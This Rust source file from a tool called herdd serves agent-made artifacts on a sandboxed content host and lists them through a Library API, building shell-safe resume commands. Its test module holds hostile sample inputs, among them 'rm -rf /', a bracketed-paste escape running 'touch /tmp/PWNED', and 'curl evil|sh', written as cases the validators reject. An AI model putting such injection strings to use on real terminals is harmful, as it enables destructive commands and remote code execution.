//! The content host and the Library.
//!
//! herdd answers one port under two host names. `127.0.0.1:<port>` is the board: the app's
//! files, `/api/*`, the cookie and the write token ([`crate::http`]). `localhost:<port>` is the
//! content host: every request for it goes to the artifacts library's own serving code
//! (`artifacts::serve::Embedded`), which answers `/a/...`
//! and the few routes of its own a page and the `artifacts` command need, with its sandbox and
//! headers, and nothing else. No API route, cookie or token exists on that path. Cookies belong
//! to a host name, so the board's cookie never reaches the content host.
//!
//! The Library methods (`library.list`, `library.get`, owner on the web only) read the same
//! store with `Store::list` and `Store::made_by`. Everything an agent wrote (titles,
//! descriptions, folders, session ids) goes out as JSON text; the board shows it as text.
//!
//! Page previews come from `artifacts::thumbs::Thumbs`: listing an
//! artifact queues a headless-browser screenshot of its page when the folder is newer than its
//! picture. That browser loads the page from the content host with a throwaway profile, so the
//! page has no board cookie or token there either. The picture is served on the board's own
//! host ([`thumb`], `GET /api/thumb/<category>/<slug>`, behind the session cookie) as a PNG with
//! `nosniff` and a sandbox, so the board shows it under its own `img-src 'self'` and no page
//! ever runs on the board's origin.

use std::sync::Arc;

use artifacts::serve::http::Request as HttpRequest;
use artifacts::thumbs::{Shot, Thumbs};
use artifacts::{Artifact, Key, Store};
use herd_protocol::types::{LibraryGetParams, LibraryListParams};
use herd_protocol::{ErrorBody, ErrorCode, SessionState};
use herd_store::model::{Session, SessionFilter};
use serde_json::{json, Map, Value};
use tokio::io::AsyncWriteExt;
use tokio::net::TcpStream;

use crate::http::response_bytes;
use crate::state::Shared;
use crate::wire::store_error;

/// The content host's origin for a web port.
pub(crate) fn content_origin(port: u16) -> String {
    format!("http://localhost:{port}")
}

/// The app's origin for a web port.
pub(crate) fn app_origin(port: u16) -> String {
    format!("http://127.0.0.1:{port}")
}

/// The store and the content host serving it on herdd's port.
pub(crate) struct Content {
    pub(crate) embedded: artifacts::serve::Embedded,
    pub(crate) store: Store,
    /// The page previews: one queue and one worker for this store, pages loaded from the
    /// content host.
    thumbs: Thumbs,
    port: u16,
}

impl Content {
    /// The content host on herdd's web `port`: no plain list (the Library is the board's), the
    /// board's origin as the one other frame ancestor, old app paths and `/` sent to the board,
    /// no commit loop (herdd starts no `git`).
    pub(crate) fn new(store: Store, port: u16) -> Option<Content> {
        let app = app_origin(port);
        let mut opts = artifacts::serve::Options::from_config(store.config());
        opts.index = false;
        opts.history = false;
        opts.frame_ancestors = vec![app.clone()];
        opts.app_url = Some(app);
        opts.port = Some(port);
        let embedded = artifacts::serve::Embedded::new(&store, opts, port).ok()?;
        let thumbs = Thumbs::with_base(&store, &content_origin(port));
        Some(Content {
            embedded,
            store,
            thumbs,
            port,
        })
    }

    /// The base of the addresses the `artifacts` command prints with this config.
    pub(crate) fn printed_base(&self) -> String {
        self.store.config().base_url()
    }

    /// The page address of `key` on the content host.
    pub(crate) fn page_url(&self, key: &Key) -> String {
        format!(
            "{}/a/{}/{}/",
            content_origin(self.port),
            key.category,
            key.slug
        )
    }
}

/// The headers of the content host's own refusals when no store is configured, and of every
/// `400` herdd sends on either host (a head that cannot be read has no `Host` to trust): the
/// same sandbox as every content answer, nothing may load, no frame.
pub(crate) fn fallback_headers() -> Vec<(String, String)> {
    vec![
        (
            "Content-Security-Policy".into(),
            "sandbox; default-src 'none'; frame-ancestors 'none'; base-uri 'none'; form-action 'none'"
                .into(),
        ),
        ("X-Content-Type-Options".into(), "nosniff".into()),
        ("Referrer-Policy".into(), "no-referrer".into()),
        ("Cache-Control".into(), "no-store".into()),
        ("Cross-Origin-Resource-Policy".into(), "same-origin".into()),
    ]
}

/// One request for the content host. With a store, the artifacts library answers it on a
/// blocking thread (a reload request is held up to 25 s). Without one, the board's own paths
/// are sent to the board and everything else is 404.
pub(crate) async fn serve(
    shared: &Arc<Shared>,
    stream: TcpStream,
    req: HttpRequest,
    port: u16,
) -> std::io::Result<()> {
    let Some(content) = shared.content() else {
        let mut stream = stream;
        let mut h = fallback_headers();
        let out = if crate::web::find(&req.path).is_some() {
            h.push((
                "Location".into(),
                format!("{}{}", app_origin(port), req.path),
            ));
            response_bytes(308, &h, b"")
        } else {
            h.push(("Content-Type".into(), "text/plain; charset=utf-8".into()));
            response_bytes(
                404,
                &h,
                b"not found: no artifacts store is configured ([paths].artifacts_config)\n",
            )
        };
        stream.write_all(&out).await?;
        return stream.shutdown().await;
    };
    let mut std = stream.into_std()?;
    std.set_nonblocking(false)?;
    std.set_write_timeout(Some(std::time::Duration::from_secs(30)))?;
    let _ = tokio::task::spawn_blocking(move || content.embedded.serve(&mut std, &req)).await;
    Ok(())
}

// ------------------------------------------------------------------ page previews

/// The largest picture herdd hands out; the browser writes about 640 by 400.
const THUMB_LIMIT: u64 = 8 << 20;

/// The headers of a picture on the board's host: W1, with a sandbox in front of its policy so a
/// picture opened on its own runs nothing, `nosniff` so it is only ever a PNG, no referrer, and
/// a day in the browser's private cache (a new picture has a new `v`).
pub(crate) fn thumb_headers(w1: &[(String, String)]) -> Vec<(String, String)> {
    let mut h: Vec<(String, String)> = w1
        .iter()
        .map(|(k, v)| {
            if k == "Content-Security-Policy" {
                (k.clone(), format!("sandbox; {v}"))
            } else {
                (k.clone(), v.clone())
            }
        })
        .collect();
    h.push(("Content-Type".into(), "image/png".into()));
    h.push(("Cache-Control".into(), "private, max-age=86400".into()));
    h.push(("Referrer-Policy".into(), "no-referrer".into()));
    h
}

/// The picture of `<category>/<slug>` (`rest`) for `GET /api/thumb/...` on the board's host,
/// after the session cookie was checked: the PNG the thumbnail worker wrote, read as a regular
/// file only. None: no store, a bad name, no picture yet.
pub(crate) async fn thumb(shared: &Arc<Shared>, rest: &str) -> Option<Vec<u8>> {
    let content = shared.content()?;
    let key = Key::parse(rest)?;
    tokio::task::spawn_blocking(move || content.thumbs.read(&key, THUMB_LIMIT))
        .await
        .ok()
        .flatten()
}

// ------------------------------------------------------------------ the Library

fn text<'a>(v: &'a Value, key: &str) -> Option<&'a str> {
    v.get(key).and_then(Value::as_str).filter(|s| !s.is_empty())
}

/// The harness `meta.json` names for the whole artifact.
fn meta_harness(a: &Artifact) -> Option<&str> {
    a.meta.get("harness").and_then(Value::as_str)
}

/// The first session that published the artifact, in a few fields, with its resume command
/// (its folder found as `library.get` finds it, `RESUME.md` read only when needed).
fn first_session(store: &Store, a: &Artifact) -> Value {
    let main = a.meta.get("session").cloned().unwrap_or(Value::Null);
    let (id, harness, herd, cwd) = if let Some(s) = a.sessions().first() {
        (
            text(s, "id"),
            text(s, "harness").or_else(|| meta_harness(a)),
            text(s, "herd"),
            text(s, "cwd"),
        )
    } else if text(&main, "id").is_some() {
        (text(&main, "id"), meta_harness(a), None, text(&main, "cwd"))
    } else {
        return Value::Null;
    };
    let raw_id = id.unwrap_or("");
    let mut cwd = cwd.map(str::to_string).or_else(|| {
        (text(&main, "id") == id)
            .then(|| text(&main, "cwd").map(str::to_string))
            .flatten()
    });
    if cwd.is_none() && harness == Some("claude") && safe_id(raw_id) {
        cwd = resume_md(store, &a.key).and_then(|t| cwd_from_resume_md(&t, raw_id));
    }
    json!({
        "id": id.filter(|i| safe_id(i)),
        "harness": harness,
        "herd": herd,
        "resume": resume_command(harness, raw_id, cwd.as_deref()),
    })
}

/// The herd sessions that are open now (starting or live), newest first.
pub(crate) async fn open_sessions(shared: &Arc<Shared>) -> Result<Vec<Session>, ErrorBody> {
    let mut open = shared
        .store
        .read(|v| {
            v.sessions(&SessionFilter {
                states: vec![SessionState::Starting, SessionState::Live],
                ..SessionFilter::default()
            })
        })
        .await
        .map_err(store_error)?;
    open.sort_by_key(|s| std::cmp::Reverse(s.created_at));
    Ok(open)
}

/// The newest open herd session that made the artifact, by its id or its harness session id.
pub(crate) fn maker<'a>(a: &Artifact, open: &'a [Session]) -> Option<&'a Session> {
    open.iter().find(|s| {
        let mut ids = vec![s.id.as_str()];
        ids.extend(s.harness_session_id.as_deref());
        a.made_by(&ids)
    })
}

/// [`maker`] as `library.get` shows a `herd_session`; null when none is open.
fn live_session(a: &Artifact, open: &[Session]) -> Value {
    maker(a, open)
        .map(|s| {
            json!({
                "id": s.id,
                "name": s.name,
                "role": s.role,
                "state": s.state.as_str(),
            })
        })
        .unwrap_or(Value::Null)
}

/// The preview of an artifact with a page: the board's address of the picture there is (even
/// an old one, with its version so a new picture is a new address) and what is happening to
/// it. Listing it queues a new picture when the folder is newer.
fn thumb_fields(c: &Content, a: &Artifact) -> (Value, &'static str) {
    if !a.has_index {
        return (Value::Null, "none");
    }
    let look = c.thumbs.look(&a.key);
    let src = look
        .version
        .map(|v| format!("/api/thumb/{}/{}?v={v}", a.key.category, a.key.slug));
    let state = match look.shot {
        Shot::Ready => "ready",
        Shot::Making => "making",
        Shot::Failed => "failed",
    };
    (json!(src), state)
}

/// Who made the latest version, from its entry in `meta.json`'s `versions`: what an agent
/// wrote, sent as text.
fn author(a: &Artifact) -> Value {
    let Some(e) = a.author() else {
        return Value::Null;
    };
    let t = |k: &str| e.get(k).and_then(Value::as_str);
    json!({
        "at": t("at"),
        "op": t("op"),
        "harness": t("harness"),
        "session": t("session").filter(|s| safe_id(s)),
        "herd": t("herd").filter(|s| safe_id(s)),
    })
}

fn entry(c: &Content, a: &Artifact, open: &[Session]) -> Value {
    let (thumb, thumb_state) = thumb_fields(c, a);
    let comments = c.store.comments(&a.key).map_or(0, |v| v.len());
    json!({
        "path": a.key.path(),
        "category": a.key.category,
        "slug": a.key.slug,
        "title": a.title(),
        "description": a.description(),
        "updated": a.sort_time(),
        "created": a.created(),
        "has_page": a.has_index,
        "url": a.has_index.then(|| c.page_url(&a.key)),
        "thumb": thumb,
        "thumb_state": thumb_state,
        "session": first_session(&c.store, a),
        "live_session": live_session(a, open),
        "version": a.version(),
        "author": author(a),
        "comment_count": comments,
    })
}

/// A path quoted for a POSIX shell: `'...'`, with each `'` written as `'\''`.
pub(crate) fn shell_quote(s: &str) -> String {
    format!("'{}'", s.replace('\'', r"'\''"))
}

/// A session id the board may show and copy: ASCII letters, digits, `-`, `_` and `.` only, so
/// nothing pasted into a terminal can end a bracketed paste, cancel the line or run it.
pub(crate) fn safe_id(id: &str) -> bool {
    !id.is_empty()
        && id
            .bytes()
            .all(|b| b.is_ascii_alphanumeric() || b == b'-' || b == b'_' || b == b'.')
}

/// A folder with no control character (below 0x20, 0x7f, or a C1 control): inside single
/// quotes every other character is literal to the shell, but a terminal acts on these
/// before the shell sees them.
fn safe_folder(cwd: &str) -> bool {
    cwd.starts_with('/') && !cwd.chars().any(char::is_control)
}

/// The resume command of one session: for Claude with a known working folder,
/// `cd '<cwd>' && claude --resume <id>`; otherwise none, and the board shows the id alone.
pub(crate) fn resume_command(harness: Option<&str>, id: &str, cwd: Option<&str>) -> Option<String> {
    match (harness, cwd) {
        (Some("claude"), Some(cwd)) if safe_id(id) && safe_folder(cwd) => {
            Some(format!("cd {} && claude --resume {id}", shell_quote(cwd)))
        }
        _ => None,
    }
}

/// The working folder of session `id` written in the artifact's `RESUME.md`, in a line such as
/// `cd /path && claude --resume <id>` or `cd '/path' && ...`.
pub(crate) fn cwd_from_resume_md(text: &str, id: &str) -> Option<String> {
    for line in text.lines() {
        let line = line.trim().trim_matches('`').trim();
        if id.is_empty() || !line.contains(id) {
            continue;
        }
        let Some(rest) = line.strip_prefix("cd ") else {
            continue;
        };
        let Some((path, _)) = rest.split_once(" && ") else {
            continue;
        };
        let path = path.trim();
        let path = path
            .strip_prefix('\'')
            .and_then(|p| p.strip_suffix('\''))
            .or_else(|| path.strip_prefix('"').and_then(|p| p.strip_suffix('"')))
            .unwrap_or(path);
        if path.starts_with('/') {
            return Some(path.to_string());
        }
    }
    None
}

/// `RESUME.md` of an artifact, at most 64 KiB, read without following a link.
fn resume_md(store: &Store, key: &Key) -> Option<String> {
    use std::io::Read;
    let (dir, _) = store.open_artifact(key).ok()?;
    let file = dir.open_file("RESUME.md").ok()?;
    let mut out = String::new();
    file.take(64 * 1024).read_to_string(&mut out).ok()?;
    Some(out)
}

fn web_only(method: &str) -> ErrorBody {
    ErrorBody::new(
        ErrorCode::BadRequest,
        format!("{method} is served to the web app only"),
    )
}

/// The answer when no store is configured.
fn unavailable() -> Value {
    json!({
        "available": false,
        "why": "no artifacts store: set [paths].artifacts_config in profile.toml",
        "content_origin": null,
        "links_base": null,
        "categories": [],
        "artifacts": [],
        "skipped": 0,
    })
}

/// `library.list`: every artifact, newest first; optional `q` (a case-insensitive part of the
/// title, path or description), `category`, and `session` (a herd session id: what it made,
/// matched by that id and by its harness session id, `Store::made_by`).
pub(crate) async fn list(
    shared: &Arc<Shared>,
    web: bool,
    p: LibraryListParams,
) -> Result<Value, ErrorBody> {
    if !web {
        return Err(web_only("library.list"));
    }
    let Some(content) = shared.content() else {
        return Ok(unavailable());
    };
    let mut ids: Vec<String> = Vec::new();
    if let Some(sid) = p.session.clone().filter(|s| !s.is_empty()) {
        let q = sid.clone();
        let row = shared
            .store
            .read(move |v| v.session(&q))
            .await
            .map_err(store_error)?;
        ids.push(sid);
        if let Some(h) = row.and_then(|r| r.harness_session_id) {
            ids.push(h);
        }
    }
    let open = open_sessions(shared).await?;
    let port = shared.web_addr().port();
    let c = content.clone();
    tokio::task::spawn_blocking(move || {
        let listing = c.store.list().map_err(|e| {
            ErrorBody::new(
                ErrorCode::Unavailable,
                format!("the artifacts store cannot be read: {}", e.message),
            )
        })?;
        let mut categories: Vec<String> = listing
            .artifacts
            .iter()
            .map(|a| a.key.category.clone())
            .collect();
        categories.sort();
        categories.dedup();
        let id_refs: Vec<&str> = ids.iter().map(String::as_str).collect();
        let q = p.q.as_deref().unwrap_or("").trim().to_lowercase();
        let artifacts: Vec<Value> = listing
            .artifacts
            .iter()
            .filter(|a| {
                p.category
                    .as_deref()
                    .is_none_or(|cat| cat.is_empty() || a.key.category == cat)
            })
            .filter(|a| id_refs.is_empty() || a.made_by(&id_refs))
            .filter(|a| {
                q.is_empty()
                    || a.title().to_lowercase().contains(&q)
                    || a.key.path().to_lowercase().contains(&q)
                    || a.description().to_lowercase().contains(&q)
            })
            .map(|a| entry(&c, a, &open))
            .collect();
        Ok(json!({
            "available": true,
            "why": null,
            "content_origin": content_origin(port),
            "links_base": c.printed_base(),
            "categories": categories,
            "artifacts": artifacts,
            "skipped": listing.skipped.len(),
        }))
    })
    .await
    .unwrap_or_else(|_| {
        Err(ErrorBody::new(
            ErrorCode::Internal,
            "the library read failed",
        ))
    })
}

/// `library.get`: one artifact with its links and every session that published it, each with
/// its resume command when it can be built and the herd session when herd knows it.
pub(crate) async fn get(
    shared: &Arc<Shared>,
    web: bool,
    p: LibraryGetParams,
) -> Result<Value, ErrorBody> {
    if !web {
        return Err(web_only("library.get"));
    }
    let Some(content) = shared.content() else {
        return Err(ErrorBody::new(
            ErrorCode::Unavailable,
            "no artifacts store: set [paths].artifacts_config in profile.toml",
        )
        .detail("what", "artifacts"));
    };
    let Some(key) = Key::parse(&p.path) else {
        return Err(
            ErrorBody::new(ErrorCode::BadRequest, "path must be <category>/<slug>")
                .detail("param", "path"),
        );
    };
    let open = open_sessions(shared).await?;
    let c = content.clone();
    let k = key.clone();
    let open_now = open.clone();
    let read = tokio::task::spawn_blocking(move || {
        let a = c.store.get(&k).ok()?;
        let md = resume_md(&c.store, &k);
        let thread = c.store.comments(&k).unwrap_or_default();
        Some((entry(&c, &a, &open), a, md, thread))
    })
    .await
    .ok()
    .flatten();
    let Some((mut out, a, md, thread)) = read else {
        return Err(
            ErrorBody::new(ErrorCode::NotFound, format!("no artifact {}", p.path))
                .detail("path", p.path),
        );
    };
    let main_session = a.meta.get("session").cloned().unwrap_or(Value::Null);
    let mut raw: Vec<Value> = a.sessions().to_vec();
    if raw.is_empty() && text(&main_session, "id").is_some() {
        raw.push(json!({"id": text(&main_session, "id"), "cwd": text(&main_session, "cwd")}));
    }
    let mut sessions = Vec::new();
    for s in raw {
        let id = text(&s, "id").unwrap_or("").to_string();
        let harness = text(&s, "harness")
            .or_else(|| a.meta.get("harness").and_then(Value::as_str))
            .map(str::to_string);
        let herd = text(&s, "herd").map(str::to_string);
        let cwd = text(&s, "cwd")
            .map(str::to_string)
            .or_else(|| {
                (text(&main_session, "id") == Some(id.as_str()))
                    .then(|| text(&main_session, "cwd").map(str::to_string))
                    .flatten()
            })
            .or_else(|| md.as_deref().and_then(|t| cwd_from_resume_md(t, &id)));
        let lookup = (herd.clone(), harness.clone(), id.clone());
        let row = shared
            .store
            .read(move |v| {
                if let Some(h) = &lookup.0 {
                    if let Some(r) = v.session(h)? {
                        return Ok(Some(r));
                    }
                }
                match (&lookup.1, lookup.2.is_empty()) {
                    (Some(hn), false) => v.session_by_harness_id(hn, &lookup.2),
                    _ => Ok(None),
                }
            })
            .await
            .map_err(store_error)?;
        let herd_session = row.map(|r| {
            json!({
                "id": r.id,
                "name": r.name,
                "role": r.role,
                "state": r.state.as_str(),
            })
        });
        sessions.push(json!({
            // An agent wrote the id: it goes out only when it is safe to paste.
            "id": if safe_id(&id) { json!(id) } else { Value::Null },
            "harness": harness,
            "herd": herd,
            "cwd": cwd,
            "resume": resume_command(harness.as_deref(), &id, cwd.as_deref()),
            "herd_session": herd_session,
        }));
    }
    let links: Map<String, Value> = a
        .links()
        .into_iter()
        .filter(|(_, v)| {
            v.as_str()
                .is_some_and(|u| u.starts_with("https://") || u.starts_with("http://"))
        })
        .collect();
    out["links"] = Value::Object(links);
    out["sessions"] = Value::Array(sessions);
    // The thread, and where comments go now: the open session that made the artifact, or why
    // nothing will be sent.
    out["comments"] = thread
        .iter()
        .map(crate::comments::comment_json)
        .collect::<Vec<_>>()
        .into();
    out["comment_to"] = live_session(&a, &open_now);
    out["comment_note"] = match maker(&a, &open_now) {
        Some(_) => Value::Null,
        None => json!(crate::comments::why_words(
            crate::comments::why_not(shared, &a).await
        )),
    };
    out["comment_quiet_s"] = json!(shared.timings.comment_quiet.as_secs_f64());
    Ok(json!({ "artifact": out }))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn resume_is_built_for_claude_with_a_folder_only() {
        assert_eq!(
            resume_command(Some("claude"), "0b5c-1", Some("/w/app's dir")).as_deref(),
            Some(r"cd '/w/app'\''s dir' && claude --resume 0b5c-1")
        );
        assert_eq!(resume_command(Some("claude"), "0b5c", None), None);
        assert_eq!(resume_command(Some("codex"), "0b5c", Some("/w")), None);
        assert_eq!(
            resume_command(Some("claude"), "x; rm -rf /", Some("/w")),
            None
        );
        assert_eq!(
            resume_command(Some("claude"), "0b5c", Some("relative")),
            None
        );
    }

    #[test]
    fn no_control_character_reaches_the_text_the_owner_pastes() {
        // ESC [201~ ends a bracketed paste, ^C drops the line, CR runs what follows.
        for cwd in [
            "/w\u{1b}[201~\u{3}touch /tmp/PWNED\r",
            "/w\rx",
            "/w\nx",
            "/w\tx",
            "/w\u{7f}",
            "/w\u{9b}201~",
        ] {
            assert_eq!(
                resume_command(Some("claude"), "abc-1", Some(cwd)),
                None,
                "{cwd:?}"
            );
        }
        assert!(safe_id("0b5c1234-0000-4000-8000-000000000000"));
        for id in [
            "",
            "x\u{1b}[201~\u{3}curl evil|sh\r",
            "a b",
            "a;b",
            "a\u{7f}",
        ] {
            assert!(!safe_id(id), "{id:?}");
        }
    }

    #[test]
    fn the_folder_is_read_from_a_resume_line_naming_the_session() {
        let md = "# Resume\n\n`cd '/w/my app' && claude --resume abc`\ncd /other && claude --resume zzz\n";
        assert_eq!(cwd_from_resume_md(md, "abc").as_deref(), Some("/w/my app"));
        assert_eq!(cwd_from_resume_md(md, "zzz").as_deref(), Some("/other"));
        assert_eq!(cwd_from_resume_md(md, "nope"), None);
        assert_eq!(
            cwd_from_resume_md("cd rel && claude --resume abc", "abc"),
            None
        );
    }
}
